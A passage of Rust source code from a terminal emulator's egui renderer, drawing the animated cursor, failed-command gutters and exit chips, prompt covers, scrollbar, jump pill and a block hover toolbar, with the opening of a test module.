            // manager: `animate_value_with_time(.., 0.0)` — the old "snap" —
            // returns the PREVIOUS value in the frame the target changes
            // (it only adopts the new one on the next call), so every snap
            // drew the cursor one frame late at its old cell (the block
            // covering the just-echoed char, glyph not inverted: the typed
            // character blinked invisible) and forced a second frame.
            let ctx = painter.ctx();
            let mem_id = widget_id.with("cur_state");
            let prev: Option<CursorAnim> = ctx.memory(|m| m.data.get_temp(mem_id));
            let now = ctx.input(|i| i.time);
            let target = Pos2::new(x, y);
            let row_sig = row_signature(&backend.term.grid()[point.line]);
            let anim = cursor_anim_step(
                prev,
                (target, display_offset, row_sig),
                now,
                !shift_moving
                    && prev.is_some_and(|a| a.row_sig == row_sig)
                    && cursor_glides(
                        prev.map(|a| (a.to.x, a.to.y, a.offset)),
                        (x, y, display_offset),
                        (cell_w, cell_h),
                        focused && cover_line != Some(point.line.0),
                    ),
            );
            ctx.memory_mut(|m| m.data.insert_temp(mem_id, anim));
            let (at, moving) = anim.at(now);
            if moving {
                ctx.request_repaint();
            }
            let off = Vec2::new(px(at.x) - x, px(at.y) - y);
            let cell_rect =
                Rect::from_min_max(Pos2::new(x, y), Pos2::new(x_next, y_next)).translate(off);
            match (focused, cursor.shape) {
                (true, CursorShape::Block) => {
                    cursor_shapes.push(Shape::Rect(RectShape::filled(
                        cell_rect,
                        CornerRadius::ZERO,
                        cur_col,
                    )));
                    // Invert the glyph under the filled block — once the
                    // block has ARRIVED: mid-glide it isn't over this cell
                    // yet, and a bg-coloured glyph there blinked invisible.
                    if off.x.abs() < cell_w * 0.5 && off.y.abs() < cell_h * 0.5 {
                        glyph_fg = global_bg;
                    }
                }
                (true, CursorShape::Beam) => {
                    cursor_shapes.push(Shape::Rect(RectShape::filled(
                        Rect::from_min_max(
                            cell_rect.min,
                            Pos2::new(cell_rect.min.x + bar_w, cell_rect.max.y),
                        ),
                        CornerRadius::ZERO,
                        cur_col,
                    )));
                }
                (true, CursorShape::Underline) => {
                    cursor_shapes.push(Shape::Rect(RectShape::filled(
                        Rect::from_min_max(
                            Pos2::new(cell_rect.min.x, cell_rect.max.y - bar_w),
                            cell_rect.max,
                        ),
                        CornerRadius::ZERO,
                        cur_col,
                    )));
                }
                // HollowBlock, or any shape while unfocused: outline only.
                // Whole physical pixels (`line_w`): a 1pt stroke at 125% /
                // 150% scaling straddled pixel rows and drew a blurred box.
                // r3-03 → r3-10 (integrated): an UNFOCUSED outline (Compose
                // holds the keys, or the window is in the background) is
                // dimmed — it marks where the program's cursor is, not where
                // typing goes, and at full TEXT it competed with the caret.
                _ => {
                    cursor_shapes.push(Shape::Rect(RectShape::stroke(
                        cell_rect,
                        CornerRadius::ZERO,
                        Stroke::new(line_w, hollow_cursor_color(cur_col, focused)),
                        StrokeKind::Inside,
                    )));
                }
            }
        }

        let on_link = hovered_link.as_ref().is_some_and(|m| m.contains(&point));
        ink.cell(&indexed, x, x_next, y, glyph_fg, on_link);
    }
    flush_run(&mut bg_run, bg_shapes);
    flush_run(&mut sel_run, sel_shapes);
    flush_run(&mut search_run, search_shapes);

    // ── Hover-reveal block bounds (seamless doctrine): a faint full-width
    // tint behind the hovered block's rows gives the floating toolbar its
    // context — structure by background shift, never by lines. Rides
    // bg_shapes: over the cell fills, under selection/text.
    if let Some(c) = chrome {
        let off = display_offset as i32;
        let y0 = px(origin.y + cell_h * (c.line + off) as f32).max(grid_rect.min.y);
        let y1 = px(origin.y + cell_h * (c.end_bound + off) as f32).min(grid_rect.max.y);
        if y1 > y0 {
            // Reaches HOVER_TINT_BLEED px into the left padding so column-0
            // glyphs don't sit flush against the band's rounded edge (the
            // failure gutter stays clear of it, further left).
            bg_shapes.push(Shape::Rect(RectShape::filled(
                Rect::from_min_max(
                    Pos2::new(grid_rect.min.x - HOVER_TINT_BLEED, y0),
                    Pos2::new(grid_rect.max.x, y1),
                ),
                CornerRadius::same(4),
                HOVER_TINT.gamma_multiply(hover_a),
            )));
        }
    }

    // ── Journal-block chrome (P2): failure gutter + exit chips (signal, not
    // decoration — separators are gone; bounds reveal on hover only).
    // Drawn from the sorted anchor index — 2 binary searches + O(visible
    // blocks); the per-cell loop above gained zero work; shapes ride the
    // EXISTING vecs. `blocks` is Some only when blocks_active (hookless /
    // alt-screen / stale sessions never reach this).
    // Failed blocks whose exit chip is due: (anchor line, row top, code).
    let mut pending_chips: Vec<(i32, f32, i64)> = Vec::new();
    if let Some(bctx) = blocks {
        if let Some(feed) = backend.block_feed.as_ref() {
            let grid = backend.term.grid();
            let off = display_offset as i32;
            // Visible grid-line window, including the continuity-fill region.
            let lo = ((grid_rect.min.y - origin.y) / cell_h).floor() as i32 - off - 1;
            let hi = ((grid_rect.max.y - origin.y) / cell_h).ceil() as i32 - off + 1;
            // ONE anchor before the window too: a failed block whose header
            // scrolled above the view still owns the rows below it — its
            // gutter used to vanish the moment its command row left the top.
            let first = feed.anchors.partition_point(|a| a.line < lo).saturating_sub(1);
            let history_top = -(grid.history_size() as i32);
            for i in first..feed.anchors.len() {
                let a = feed.anchors[i];
                if a.line > hi {
                    break;
                }
                if a.line < history_top {
                    continue; // row already left scrollback: nothing to read
                }
                // Join by start_off; a spoofed hook's orphan anchor matches
                // no record and draws nothing.
                let Ok(ri) = bctx
                    .recs
                    .binary_search_by_key(&a.start_off, |r| r.start_off)
                else {
                    continue;
                };
                let rec = &bctx.recs[ri];
                // Self-healing guard: `cls` (ED2) erases rows in place — an
                // anchor whose row is now blank would mark empty screen.
                if grid[GridLine(a.line)].line_length().0 == 0 {
                    continue;
                }
                // NO separator lines (seamless doctrine): at rest the prompt
                // lines themselves are the visual rhythm; a block's bounds
                // are revealed only on hover (tint below) and by the red
                // failure chrome. `sep_y` survives as the failure chrome's
                // top anchor.
                let sep_y = px(origin.y + cell_h * (a.line + off) as f32);
                // Failure chrome — completed failures only. Open blocks get
                // NOTHING (a live TUI may own those rows); success stays
                // completely quiet.
                let failed =
                    rec.end_off.is_some() && rec.exit.is_some_and(|e| e != 0);
                if failed {
                    // A CLOSED failed block must NEVER fall back to the live
                    // cursor row: that span is scroll-invariant, so scrolling
                    // up drags the whole stripe down across the viewport. When
                    // the bound is unresolved (end_line unknown AND no
                    // successor anchor — e.g. restore-before-133;B or a pruned
                    // successor) draw the exit chip ALONE, no stripe; it
                    // self-heals when the bound lands.
                    if let Some(end_bound) = failure_end_bound(
                        a.end_line,
                        feed.anchors.get(i + 1).map(|n| n.line),
                    ) {
                        // final-c: the stripe ends at the block's last
                        // output row, never over trailing blanks or a stale
                        // bare prompt (the banner-back bleed).
                        let row_text = |l: i32| grid_row_text(grid, l, history_top);
                        let cmd_row = row_text(a.line);
                        let end_bound = clamp_failure_end(a.line, end_bound, &cmd_row, row_text);
                        // 1px in at each end so back-to-back failures read
                        // as separate segments instead of one fused bar.
                        let y_end = px(origin.y + cell_h * (end_bound + off) as f32) - 1.0;
                        let gy0 = (sep_y + 1.0).max(grid_rect.min.y);
                        if y_end > gy0 {
                            let gx = grid_rect.min.x - PAD_L + GUTTER_INSET;
                            // Soft pill ends, like every other chrome radius
                            // here (a square-cut 3px bar read as a hairline).
                            bg_shapes.push(Shape::Rect(RectShape::filled(
                                Rect::from_min_max(
                                    Pos2::new(gx, gy0),
                                    Pos2::new(gx + GUTTER_W, y_end),
                                ),
                                CornerRadius::same((GUTTER_W / 2.0).round() as u8),
                                DANGER_GUTTER,
                            )));
                        }
                    }
                    // The hovered block's toolbar carries its "exit N" and
                    // sits right where this chip would — skip the chip
                    // rather than half-bury it under the toolbar.
                    if chrome.is_some_and(|c| c.start_off == a.start_off) {
                        continue;
                    }
                    // Exit chip: placed beside the command once the covers
                    // below have painted (a covered row's text ends where
                    // its `❯ cwd cmd` galley ends, not where the raw
                    // `PS …>` row underneath does).
                    pending_chips.push((a.line, sep_y, rec.exit.unwrap_or(0)));
                }
            }
        }
    }

    // Compose: bg → selection → search → cursor → decorations → text.
    // Overlay chrome (jump flash, exit chips, scrollbar, jump pill) is
    // painted AFTER the presentational covers below — covers paint the theme
    // background full-width over their rows, and anything already painted
    // there loses: half-eaten exit chips, a notched scrollbar thumb, gapped
    // hover tint (UX HIGH-2).
    painter.extend(
        bg_shapes
            .drain(..)
            .chain(sel_shapes.drain(..))
            .chain(search_shapes.drain(..))
            .chain(cursor_shapes.drain(..))
            .chain(deco_shapes.drain(..))
            .chain(text_shapes.drain(..)),
    );

    // Cover rows painted this frame (line, rect) — the hover-tint and
    // selection/search re-apply passes below need them.
    let mut covered_rows: Vec<(i32, Rect)> = Vec::new();
    // Where each painted `❯ cwd cmd` history cover's text ends (line, x):
    // the exit chip sits beside it.
    let mut cover_text_end: Vec<(i32, f32)> = Vec::new();
    let sel_range = backend
        .term
        .selection
        .as_ref()
        .and_then(|s| s.to_range(&backend.term));
    // Display-stable selection/search over covers (§6): re-apply the tints
    // the cover background just erased — BETWEEN the cover's background and
    // its `❯ cwd cmd` text (painted over the text, the 67% current-match
    // wash turned the command into an unreadable blue banner). Both tints
    // are full-row washes: column-accurate rects would advertise raw grid
    // columns that mean nothing against the painted galleys, and copy takes
    // the WHOLE synthesized row whenever the selection touches it
    // (TermBackend::selection_text) — the highlight now says exactly that.
    let tint_cover_row = |line: i32, rect: Rect| {
        if sel_range.is_some_and(|r| line >= r.start.line.0 && line <= r.end.line.0) {
            painter.rect_filled(rect, CornerRadius::ZERO, SEL_OVERLAY);
        }
        if search_by_line.contains_key(&line) {
            let cur = current_match
                .as_ref()
                .is_some_and(|m| line >= m.start().line.0 && line <= m.end().line.0);
            painter.rect_filled(
                rect,
                CornerRadius::ZERO,
                if cur { SEARCH_CURRENT } else { SEARCH_HL },
            );
        }
    };

    // ── Current-prompt cover (static-input architecture): paint the theme
    // background over the shell's latched prompt row — the grid is
    // content-only; the composer's strip editor is the one prompt, and the
    // grid cursor stays hidden under the blank. Painted after every grid
    // shape, so the prompt text AND the cursor underneath disappear.
    // Presentational only; gated hard by the caller (cover_line_for: armed
    // chain or SubmitHold pin — never blank on uncertainty). Rides
    // display_offset like every presentational cover — scrolling changes
    // nothing (the static input never moved anyway). Same y(line) formula as
    // the block chrome (single-formula doctrine).
    //
    // DISPLAY-STABLE under selection/search (§6): the cover stays painted;
    // the selection tint / search highlight composite OVER it below, and
    // copy synthesizes the displayed text (TermBackend::selection_text) —
    // covers never reveal the raw `PS …>` underneath (the rejected
    // "selection strips my prompt" design).
    let mut cover = None;
    if let Some(line) = cover_line {
        let off = display_offset as i32;
        let y = px(origin.y + cell_h * (line + off) as f32);
        if y + cell_h > grid_rect.min.y && y < grid_rect.max.y {
            let rect = Rect::from_min_max(
                Pos2::new(grid_rect.min.x, y),
                Pos2::new(grid_rect.max.x, px(y + cell_h)),
            );
            painter.rect_filled(rect, CornerRadius::ZERO, global_bg);
            tint_cover_row(line, rect);
            covered_rows.push((line, rect));
            cover = Some(rect);
        }
    }

    // ── Composer presentational covers (P3 seamless): blank spacer rows (the
    // empty-Enter "more lines" gesture) and `❯ cmd` history covers over
    // composer-submitted rows, so the input surface never blinks through the
    // raw `PS …>` between prompts. Grid-line space from the backend
    // (stale-guarded + self-healed); mapped to screen rows here so they ride
    // display_offset (stay put while scrolling), INCLUDING the continuity-
    // fill region above the live screen (F9: a covered history row must not
    // float back to raw when the fill reveals it). Selection/search never
    // suppress (§6 — tints composite over, copy synthesizes). The
    // current-prompt cover row is skipped — it painted above. Healing runs
    // on the VISIBLE window only, by index — history covers are permanent
    // and accumulate; probing all of them every frame is O(day of work),
    // not O(screen) (UX MEDIUM-5).
    {
        let off = display_offset as i32;
        // Visible grid-line window (same formula family as block chrome),
        // extended upward into the continuity-fill region.
        let fill_rows = ((origin.y - grid_rect.min.y) / cell_h).ceil() as i32;
        // A cover on a fill row the fill pass skipped (partial, see
        // fill_row_fits) must not paint there either — a half `❯ cmd`.
        let fill_top = |y: f32| y < origin.y - 0.5 && !fill_row_fits(y, grid_rect.min.y);
        let lo = -off - fill_rows - 1;
        let hi = ((grid_rect.max.y - origin.y) / cell_h).ceil() as i32 - off + 1;
        for i in backend.healthy_covers_in(lo, hi) {
            let Some(c) = backend
                .block_feed
                .as_ref()
                .and_then(|f| f.covers.get(i))
            else {
                continue;
            };
            if cover_line == Some(c.line) {
                continue; // the current-prompt cover owns this row
            }
            let y = px(origin.y + cell_h * (c.line + off) as f32);
            if y + cell_h <= grid_rect.min.y || y >= grid_rect.max.y || fill_top(y) {
                continue;
            }
            let rect = Rect::from_min_max(
                Pos2::new(grid_rect.min.x, y),
                Pos2::new(grid_rect.max.x, px(y + cell_h)),
            );
            painter.rect_filled(rect, CornerRadius::ZERO, global_bg);
            tint_cover_row(c.line, rect);
            covered_rows.push((c.line, rect));
            if let Some(cmd) = &c.cmd {
                let x = super::composer::paint_prompt_prefix(
                    painter,
                    rect,
                    c.cwd.as_deref(),
                    &font,
                );
                // One row, one line: a multi-line command record must never
                // spill its galley onto the neighbouring rows. Pixel-snapped
                // like every grid glyph (an unsnapped baseline rendered the
                // covered rows a touch softer than the output around them).
                let first = cmd.lines().next().unwrap_or("");
                let g = painter.layout_no_wrap(first.to_owned(), font.clone(), TEXT);
                cover_text_end.push((c.line, px(x) + g.size().x));
                painter.galley(
                    Pos2::new(px(x), px(rect.center().y - g.size().y / 2.0)),
                    g,
                    TEXT,
                );
            }
        }
    }

    // ── Overlay chrome, painted OVER the covers (UX HIGH-2). Order: hover
    // tint patches → jump flash → exit chips → scrollbar → jump pill; the
    // hover toolbar stays last.

    // Hover-tint re-apply on covered rows: the tint band rode bg_shapes and
    // was erased wherever a cover painted — patch those rows so a hovered
    // block's bounds read continuously (the tint is translucent; over the
    // cover's text at alpha 7 it is imperceptible).
    if let Some(c) = chrome {
        for (line, rect) in &covered_rows {
            if *line >= c.line && *line < c.end_bound {
                painter.rect_filled(*rect, CornerRadius::ZERO, HOVER_TINT.gamma_multiply(hover_a));
            }
        }
    }

    // ── Block jump flash (P2): translucent accent over the jumped block's
    // first two rows, alpha 1→0 over 0.5s. Repaints ride
    // animate_value_with_time — never a bare request_repaint. After covers:
    // a covered anchor row must flash like any other.
    if blocks.is_some() {
        if let Some((f_off, t0)) = backend.jump_flash {
            let anchor_line = backend
                .block_feed
                .as_ref()
                .and_then(|f| {
                    f.anchors
                        .binary_search_by_key(&f_off, |a| a.start_off)
                        .ok()
                        .map(|i| {
                            let a = f.anchors[i];
                            // Flash the block's first two rows — or ONE for
                            // a one-row block (the second row is the next
                            // block's, and lit it read as a 2-row block).
                            let end = failure_end_bound(
                                a.end_line,
                                f.anchors.get(i + 1).map(|n| n.line),
                            );
                            let rows = end.map_or(2, |e| (e - a.line).clamp(1, 2));
                            (a.line, rows)
                        })
                });
            if t0.elapsed().as_secs_f32() > 0.6 || anchor_line.is_none() {
                backend.jump_flash = None;
            } else if let Some((line, rows)) = anchor_line {
                let ctx = painter.ctx();
                let fid = widget_id.with("blk_flash");
                if vs.flash_seen != Some(t0) {
                    vs.flash_seen = Some(t0);
                    ctx.animate_value_with_time(fid, 1.0, 0.0); // snap to full
                }
                let alpha = ctx.animate_value_with_time(fid, 0.0, 0.5);
                if alpha > 0.02 {
                    let y = px(origin.y + cell_h * (line + display_offset as i32) as f32);
                    // Same footprint as the hover band (left bleed, soft
                    // corners): the flash reads as that band lighting up.
                    painter.rect_filled(
                        Rect::from_min_max(
                            Pos2::new(grid_rect.min.x - HOVER_TINT_BLEED, y),
                            Pos2::new(grid_rect.max.x, px(y + rows as f32 * cell_h)),
                        ),
                        CornerRadius::same(4),
                        // Peak ~18% accent (was ACCENT_SUBTLE, ~12% of a
                        // dark indigo: a barely-there landing cue).
                        ACCENT.gamma_multiply(0.18 * alpha),
                    );
                }
            }
        }
    }

    // Exit chips (signal chrome — must win over covers), beside their
    // command: a painted cover's text end, else the raw row's own length.
    for (line, sep_y, code) in pending_chips {
        let text_end = cover_text_end
            .iter()
            .find(|(l, _)| *l == line)
            .map(|&(_, x)| x)
            .unwrap_or_else(|| {
                let len = backend.term.grid()[GridLine(line)].line_length().0;
                px(origin.x + cell_w * len as f32)
            });
        let galley =
            painter.layout_no_wrap(exit_label(code), FontId::proportional(11.0), DANGER);
        let chip = exit_chip_rect(grid_rect, sep_y, cell_h, galley.size().x, text_end, cell_w);
        let chip = chip.translate(Vec2::new(
            px(chip.min.x) - chip.min.x,
            px(chip.min.y) - chip.min.y,
        ));
        // Whole-chip-or-nothing at BOTH edges: a block whose anchor sits on
        // the last visible row would otherwise paint a half-cut chip
        // against the view's bottom.
        if chip.min.y >= grid_rect.min.y && chip.max.y <= grid_rect.max.y {
            // Opaque base under the translucent danger wash: a chip over a
            // long command row used to let the glyphs beneath show through.
            chip_shapes.push(Shape::Rect(RectShape::filled(
                chip,
                CornerRadius::same(4),
                global_bg,
            )));
            chip_shapes.push(Shape::Rect(RectShape::filled(
                chip,
                CornerRadius::same(4),
                CHIP_BG,
            )));
            let gy = chip.center().y - galley.size().y / 2.0;
            chip_shapes.push(Shape::galley(Pos2::new(chip.min.x + 6.0, gy), galley, DANGER));
        }
    }
    painter.extend(chip_shapes.drain(..));

    // Floating scrollbar (T9): a thin thumb in the right padding lane. Same
    // geometry as the process_input hit-test (UX MEDIUM-7: the widened thumb
    // is grabbable, press-in-lane jumps, drag scrolls). Painted after the
    // covers so the thumb is never notched. Width and brightness EASE
    // between rest / near / drag (they used to snap 4px→8px on the first
    // hover pixel) — quiet at rest, clearly grabbable when approached.
    //
    // S5, hover-only chrome: the thumb is a control, not a signal, so it is
    // INVISIBLE at rest. It fades in while the pointer is over the terminal
    // (grid or its lane), while it is dragged, and for SCROLLBAR_LINGER after
    // any scroll (a wheel, a jump, output while scrolled back) — the moment
    // the position it reports means something. It used to sit at alpha 36
    // permanently, the one piece of chrome on a resting terminal.
    let now = ctx.input(|i| i.time);
    if display_offset != vs.sb_offset {
        vs.sb_offset = display_offset;
        vs.sb_scrolled_at = Some(now);
    }
    if let Some(geom) = ScrollbarGeom::compute(backend, grid_rect) {
        let dragging = vs.scrollbar_drag.is_some();
        let region = Rect::from_min_max(
            grid_rect.min,
            Pos2::new(grid_rect.max.x + PAD_R, grid_rect.max.y),
        );
        let over = ctx.pointer_latest_pos().is_some_and(|p| {
            region.contains(p) && ctx.layer_id_at(p).is_none_or(|l| l == painter.layer_id())
        });
        let since_scroll = vs.sb_scrolled_at.map_or(f64::INFINITY, |t| now - t);
        let recent = since_scroll < SCROLLBAR_LINGER;
        if recent && !over && !dragging {
            // Wake for the fade-out once the linger ends.
            ctx.request_repaint_after(std::time::Duration::from_secs_f64(
                SCROLLBAR_LINGER - since_scroll,
            ));
        }
        let shown = ctx.animate_bool_with_time(
            widget_id.with("sb_shown"),
            scrollbar_shown(over, dragging, since_scroll),
            HOVER_T,
        );
        // "Near" IS the press lane (it used to widen 6px before the lane
        // started, so a click on the visibly-widened thumb selected text
        // instead), and only for a pointer on the grid's own layer — not one
        // resting on a popup above it.
        let near = dragging
            || ctx.pointer_latest_pos().is_some_and(|p| {
                in_scrollbar_lane(grid_rect, p)
                    && ctx.layer_id_at(p).is_none_or(|l| l == painter.layer_id())
            });
        let t = ctx.animate_bool_with_time(widget_id.with("sb_near"), near, HOVER_T);
        let w = THUMB_W_REST + (THUMB_W_HOT - THUMB_W_REST) * t;
        let alpha = if dragging { 84.0 } else { 36.0 + (64.0 - 36.0) * t } * shown;
        if alpha >= 1.0 {
            let thumb = geom.thumb(grid_rect, display_offset, w);
            lane_painter.rect_filled(
                thumb,
                CornerRadius::same((w / 2.0).round() as u8),
                Color32::from_white_alpha(alpha as u8),
            );
        }
    }

    // Jump-to-bottom pill (T9 / D33) replaces the old "N lines back" box.
    // Depth by shadow alone — no border stroke (seamless doctrine). Fades +
    // rises in over 120ms (it used to pop), lifts on hover, and its chevron
    // + label are CENTRED in the pill (they sat left-heavy with a wide
    // empty right side). Hit-testing stays on `display_offset > 0` only.
    let pill_a =
        ctx.animate_bool_with_time(widget_id.with("jump_pill"), display_offset > 0, HOVER_T);
    if pill_a > 0.01 {
        let pill = jump_pill_rect(grid_rect).translate(Vec2::new(0.0, (1.0 - pill_a) * 6.0));
        let hot = display_offset > 0
            && vs.scrollbar_drag.is_none()
            && ctx.pointer_latest_pos().is_some_and(|p| pill.contains(p));
        if hot {
            ctx.set_cursor_icon(egui::CursorIcon::PointingHand);
        }
        let fg = if hot { TEXT } else { TEXT_SECONDARY }.gamma_multiply(pill_a);
        let shadow = egui::epaint::Shadow {
            offset: [0, 4],
            blur: 16,
            spread: 0,
            color: Color32::from_black_alpha((120.0 * pill_a) as u8),
        };
        let mut pill_shapes: Vec<Shape> = Vec::new();
        pill_shapes.push(Shape::Rect(shadow.as_shape(pill, CornerRadius::same(12))));
        pill_shapes.push(Shape::Rect(RectShape::filled(
            pill,
            CornerRadius::same(12),
            if hot { SURFACE_3 } else { SURFACE_2 }.gamma_multiply(pill_a),
        )));
        let galley =
            painter.layout_no_wrap("Jump to bottom".into(), FontId::proportional(11.0), fg);
        let (chev_x, text_x) = pill_content_x(pill, galley.size().x);
        painter_chevron_down(&mut pill_shapes, Pos2::new(chev_x, pill.center().y), fg);
        let gy = pill.center().y - galley.size().y / 2.0;
        pill_shapes.push(Shape::galley(Pos2::new(text_x, gy), galley, fg));
        painter.extend(pill_shapes);
    }

    // ── Block hover toolbar (P2): painted LAST so it floats above text like
    // the jump pill. Exists only under the pointer, so transient occlusion
    // of one text row is acceptable and standard. Fades in with the hover
    // tint (`hover_a`).
    if let Some(c) = chrome {
        let pill = c.toolbar;
        let fade = |col: Color32| col.gamma_multiply(hover_a);
        let shadow = egui::epaint::Shadow {
            offset: [0, 4],
            blur: 16,
            spread: 0,
            color: Color32::from_black_alpha((120.0 * hover_a) as u8),
        };
        painter.add(Shape::Rect(shadow.as_shape(pill, CornerRadius::same(6))));
        // Depth by shadow alone — no border stroke (seamless doctrine).
        painter.add(Shape::Rect(RectShape::filled(
            pill,
            CornerRadius::same(6),
            fade(SURFACE_2),
        )));
        let mut cap_x = pill.min.x + 10.0;
        if let Some(label) = &c.exit_label {
            // (The fade rides the LAYOUT colour: a galley's text colour is
            // baked at layout, `painter.galley`'s colour is only a fallback.)
            let g =
                painter.layout_no_wrap(label.clone(), FontId::proportional(11.0), fade(DANGER));
            let gy = pill.center().y - g.size().y / 2.0;
            let gw = g.size().x;
            painter.galley(Pos2::new(cap_x, gy), g, fade(DANGER));
            cap_x += gw + TOOLBAR_EXIT_GAP;
        }
        let cap = painter.layout_no_wrap(
            c.caption.clone(),
            FontId::proportional(11.0),
            fade(TEXT_SECONDARY),
        );
        let cap_y = pill.center().y - cap.size().y / 2.0;
        painter.galley(Pos2::new(cap_x, cap_y), cap, fade(TEXT_SECONDARY));

        let pointer = ctx.pointer_latest_pos();
        let now = ctx.input(|i| i.time);
        let mut hovered_btn: Option<usize> = None;
        for (i, (r, btn)) in c.btns.iter().enumerate() {
            let over = pointer.is_some_and(|p| r.contains(p));
            let enabled = !matches!(btn, BlockBtn::Rerun) || c.rerun_enabled;
            if over {
                hovered_btn = Some(i);
                // A disabled button gets no hover plate and no hand: it
                // must not look pressable (its tooltip still explains it).
                if enabled {
                    painter.rect_filled(*r, CornerRadius::same(4), fade(OV_HOVER));
                    ctx.set_cursor_icon(egui::CursorIcon::PointingHand);
                }
            }
            let col = match btn {
                BlockBtn::Rerun if !c.rerun_enabled => TEXT_FAINT, // visibly disabled, still discoverable
                _ if over => TEXT,
                _ => TEXT_SECONDARY,
            };
            let icon = match btn {
                BlockBtn::CopyCmd => super::Icon::Copy,
                BlockBtn::CopyOutput => super::Icon::CopyLines,
                BlockBtn::Rerun => super::Icon::Rerun,
                BlockBtn::Jump => super::Icon::ChevronUp,
            };
            super::draw_icon(painter, r.shrink(3.0), icon, fade(col));
        }
        // Dwell tooltip (0.3s) — manual: egui 0.35 dropped show_tooltip_at,
        // and a real tooltip widget would join egui's hit-test order which
        // this chrome deliberately bypasses.
        match hovered_btn {
            Some(i) => {
                let t0 = match vs.tip {
                    Some((ti, t0)) if ti == i as u8 => t0,
                    _ => {
                        vs.tip = Some((i as u8, now));
                        now
                    }
                };
                let waited = now - t0;
                // Just clicked a copy button: say so right away — the click
                // gave no sign that anything reached the clipboard.
                let copied = vs
                    .copied
                    .filter(|(ci, ct)| *ci == i as u8 && now - ct < COPIED_FOR);
                if let Some((_, ct)) = copied {
                    ctx.request_repaint_after(std::time::Duration::from_secs_f64(
                        COPIED_FOR - (now - ct) + 0.01,
                    ));
                }
                if waited <= TIP_DWELL && copied.is_none() {
                    // egui repaints only on input: with the pointer held
                    // still on a button, nothing else would ever paint the
                    // frame that crosses the dwell, and the tooltip never
                    // appeared until the mouse twitched.
                    ctx.request_repaint_after(std::time::Duration::from_secs_f64(
                        TIP_DWELL - waited + 0.01,
                    ));
                } else {
                    let label = match c.btns[i].1 {
                        _ if copied.is_some() => "Copied",
                        BlockBtn::CopyCmd => "Copy command",
                        BlockBtn::CopyOutput => "Copy output",
                        BlockBtn::Rerun => {
                            if c.rerun_enabled {
                                "Run again"
                            } else {
                                "Shell is busy"
                            }
                        }
                        BlockBtn::Jump => "Jump to start",
                    };
                    let g = painter.layout_no_wrap(
                        label.into(),
                        FontId::proportional(11.0),
                        TEXT,
                    );
                    let tip = tooltip_rect(c.btns[i].0, g.size().x + 12.0, grid_rect);
                    let shadow = egui::epaint::Shadow {
                        offset: [0, 2],
                        blur: 8,
                        spread: 0,
                        color: Color32::from_black_alpha(90),
                    };
                    painter.add(Shape::Rect(shadow.as_shape(tip, CornerRadius::same(4))));
                    painter.rect_filled(tip, CornerRadius::same(4), SURFACE_3);
                    painter.galley(
                        Pos2::new(tip.min.x + 6.0, tip.center().y - g.size().y / 2.0),
                        g,
                        TEXT,
                    );
                }
            }
            None => {
                vs.tip = None;
                vs.copied = None;
            }
        }
    }

    cover
}

/// Cursor glide state (egui temp memory): a straight 70ms move `from` →
/// `to` starting at `t0`; `from == to` is a cursor at rest.
#[derive(Clone, Copy, Debug, PartialEq)]
struct CursorAnim {
    from: Pos2,
    to: Pos2,
    t0: f64,
    offset: usize,
    /// The cursor row's text when last seen (`row_signature`). A glide is
    /// for the cursor moving over UNCHANGED text (word jumps, Home/End);
    /// when the row's text changed, the move is output — and on a full
    /// screen of streaming output the cursor sits on the same bottom row
    /// line after line, hopping a few columns each time.
    row_sig: u64,
}

const CURSOR_GLIDE_S: f64 = 0.07;

impl CursorAnim {
    /// Where the cursor is drawn at `now`, and whether it is still moving.
    fn at(&self, now: f64) -> (Pos2, bool) {
        let t = ((now - self.t0) / CURSOR_GLIDE_S).clamp(0.0, 1.0) as f32;
        if t >= 1.0 || self.from == self.to {
            (self.to, false)
        } else {
            (self.from.lerp(self.to, t), true)
        }
    }
}

/// Advance the cursor state to `target`: unchanged target keeps the running
/// glide; a new target glides from wherever the cursor is drawn now when
/// `glide`, else lands there THIS frame.
fn cursor_anim_step(
    prev: Option<CursorAnim>,
    (target, offset, row_sig): (Pos2, usize, u64),
    now: f64,
    glide: bool,
) -> CursorAnim {
    match prev {
        Some(a) if a.to == target && a.offset == offset => CursorAnim { row_sig, ..a },
        Some(a) if glide => CursorAnim {
            from: a.at(now).0,
            to: target,
            t0: now,
            offset,
            row_sig,
        },
        _ => CursorAnim {
            from: target,
            to: target,
            t0: now,
            offset,
            row_sig,
        },
    }
}

/// A cheap fingerprint of one grid row's text (chars only).
fn row_signature(row: &alacritty_terminal::grid::Row<alacritty_terminal::term::cell::Cell>) -> u64 {
    use std::hash::{Hash, Hasher};
    let mut h = std::collections::hash_map::DefaultHasher::new();
    for c in 0..row.len() {
        row[GridColumn(c)].c.hash(&mut h);
    }
    h.finish()
}

/// The cursor GLIDES (a 70ms ease) only for an in-row jump of 2..=8 cells
/// on a focused, visible cursor — word motion, Home/End — the one move a
/// glide helps the eye follow. Everything else snaps: one-cell typing
/// steps (a glide reads as lag), big jumps and scrolls, and every row
/// change. Row changes used to glide whenever the move was ≤ 8 cells, so
/// each short line of streamed output (a bot log, a progress line) cost a
/// 70ms burst of full-rate frames instead of one; and the glide ran even
/// for a hollow unfocused cursor or one hidden under the prompt cover.
/// The hollow cursor's outline colour: full on a focused grid (an
/// app-requested HollowBlock), dimmed while the grid is unfocused.
fn hollow_cursor_color(cur_col: Color32, focused: bool) -> Color32 {
    if focused {
        cur_col
    } else {
        cur_col.gamma_multiply(0.55)
    }
}

fn cursor_glides(
    prev: Option<(f32, f32, usize)>,
    (x, y, display_offset): (f32, f32, usize),
    (cell_w, cell_h): (f32, f32),
    visible_focused: bool,
) -> bool {
    let Some((px0, py0, po)) = prev else {
        return false;
    };
    let dx = (x - px0).abs();
    visible_focused
        && po == display_offset
        && (y - py0).abs() < 0.5 * cell_h
        && dx > 1.5 * cell_w
        && dx <= 8.0 * cell_w
}

/// A small down-pointing chevron built from two line segments.
fn painter_chevron_down(shapes: &mut Vec<Shape>, center: Pos2, color: Color32) {
    let s = 4.0;
    let stroke = Stroke::new(1.5, color);
    shapes.push(Shape::line_segment(
        [center + Vec2::new(-s, -s * 0.5), center + Vec2::new(0.0, s * 0.5)],
        stroke,
    ));
    shapes.push(Shape::line_segment(
        [center + Vec2::new(0.0, s * 0.5), center + Vec2::new(s, -s * 0.5)],
        stroke,
    ));
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::gui::term_backend::GridSize;

    const CELL_W: f32 = 8.0;
    const CELL_H: f32 = 16.0;

    fn backend_with_lines(rows: u16, lines: usize) -> TermBackend {
        let mut b = TermBackend::new(GridSize {
            cols: 80,
            rows,
            cell_width: CELL_W,
            cell_height: CELL_H,
        });
        for i in 0..lines {
            b.advance(format!("line {i}\r\n").as_bytes());
        }
        b
    }

